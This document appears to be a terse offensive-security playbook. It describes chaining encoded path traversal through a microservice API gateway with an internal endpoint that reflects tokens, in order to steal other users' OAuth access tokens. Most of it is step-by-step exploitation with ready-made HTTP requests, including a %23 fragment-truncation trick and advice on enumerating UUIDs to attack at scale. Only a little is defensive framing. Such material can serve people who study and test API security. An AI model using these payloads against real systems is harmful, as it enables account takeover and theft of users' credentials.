# Microservice API Gateway Path Traversal to Internal OAuth Token Theft

## Overview

URL path segments inserted verbatim into downstream internal microservice calls without sanitization → URL-encoded `../` injection routes internal request to arbitrary endpoint.

Severe variant: internal endpoint reflects full request object (including OAuth `access_token`) in response, no internal authz checks (trusts gateway). Traversal + reflection = OAuth token theft for arbitrary users → ATO.

**Severity: P1**

## Indicators of Vulnerability

- Path segment in external URL appears in internal API path
- `%2F..%2F` injection changes response → traversal occurring
- Endpoint returns response including internal request URI/headers
- Internal services lack per-request authz, trust gateway

## Exploitation Methodology

### Step 1 — Map Internal Routing

```
External URL: https://target.example.com/api/resource/view/<SEGMENT>
Internal:     http://127.0.0.1:<PORT>/v1/resource/<SEGMENT>?param1=value&param2=value&user_id=<YOUR_USER_ID>
```

`<SEGMENT>` taken verbatim. Query params appended after.

### Step 2 — Confirm Path Traversal

```
https://target.example.com/api/resource/view/ANYID%2F..%2FANYID
```

Identical response = gateway normalizes after substitution → traversal passes through.

### Step 3 — Locate Token-Reflecting Endpoint

Probe internal API for endpoint returning full request object:
```json
{
  "request": {
    "uri": {"href": "http://127.0.0.1:<PORT>/v1/..."},
    "token": "<OAUTH_ACCESS_TOKEN>"
  }
}
```

### Step 4 — Construct Traversal Payload

Target internal URL (leaks victim's access_token):
```
http://127.0.0.1:<PORT>/v1/partners/<VICTIM_UUID>/statements/current?param1=value&user_id=<VICTIM_UUID>
```

External URL with traversal (fully encoded):
```
https://target.example.com/api/resource/view/ANYID%2F..%2F..%2F..%2Fv1%2Fpartners%2F<VICTIM_UUID>%2Fstatements%2Fcurrent%3Fparam1%3Dvalue%26user_id%3D<VICTIM_UUID>%23
```

**Critical — `%23` (`#`) fragment truncation:** Server appends own params after substituted segment. `#` makes server treat rest as fragment (discarded) → server-appended params don't corrupt injected query. `%23` survives initial parse, decoded server-side before internal URL assembly.

Resulting normalized internal request:
```
http://127.0.0.1:<PORT>/v1/partners/<VICTIM_UUID>/statements/current?param1=value&user_id=<VICTIM_UUID>
```

### Step 5 — Extract OAuth Token

```json
{
  "request": {
    "uri": {"href": "http://127.0.0.1:<PORT>/v1/partners/<VICTIM_UUID>/statements/current?..."},
    "token": "<VICTIM_OAUTH_ACCESS_TOKEN>"
  }
}
```

### Step 6 — Exploit Missing Internal Authorization

Internal service has no authz checks. Substitute any valid UUID → that user's OAuth token returned.

## Example Requests

**Traversal confirmation:**
```http
GET /api/resource/view/ANYID%2F..%2FANYID HTTP/1.1
Host: target.example.com
Cookie: session=<YOUR_SESSION>
```

**Token theft:**
```http
GET /api/resource/view/ANYID%2F..%2F..%2F..%2Fv1%2Fpartners%2F<VICTIM_UUID>%2Fstatements%2Fcurrent%3Fparam1%3Dvalue%26user_id%3D<VICTIM_UUID>%23 HTTP/1.1
Host: target.example.com
Cookie: session=<YOUR_SESSION>
```

**Vulnerable response:**
```json
{
  "request": {
    "uri": {"href": "http://127.0.0.1:<PORT>/v1/partners/<VICTIM_UUID>/statements/current?..."},
    "token": "eyJ...<VICTIM_OAUTH_TOKEN>"
  }
}
```

## Key Takeaways

| Technique | Detail |
|-----------|--------|
| Path traversal via encoded slashes | `%2F..%2F` in path inserted into internal URL; normalized server-side after substitution |
| `%23` fragment truncation | Encoding `#` as `%23` makes assembled URL treat appended params as fragment, discarded |
| Insecure request reflection | Endpoints serializing inbound request (including bearer) = critical even without traversal |
| Gateway-only authz | Internal services trusting gateway = fully exploitable once routing subverted |
| UUID enumeration / IDOR | Internal UUIDs disclosed in API responses → enumerate for scale |
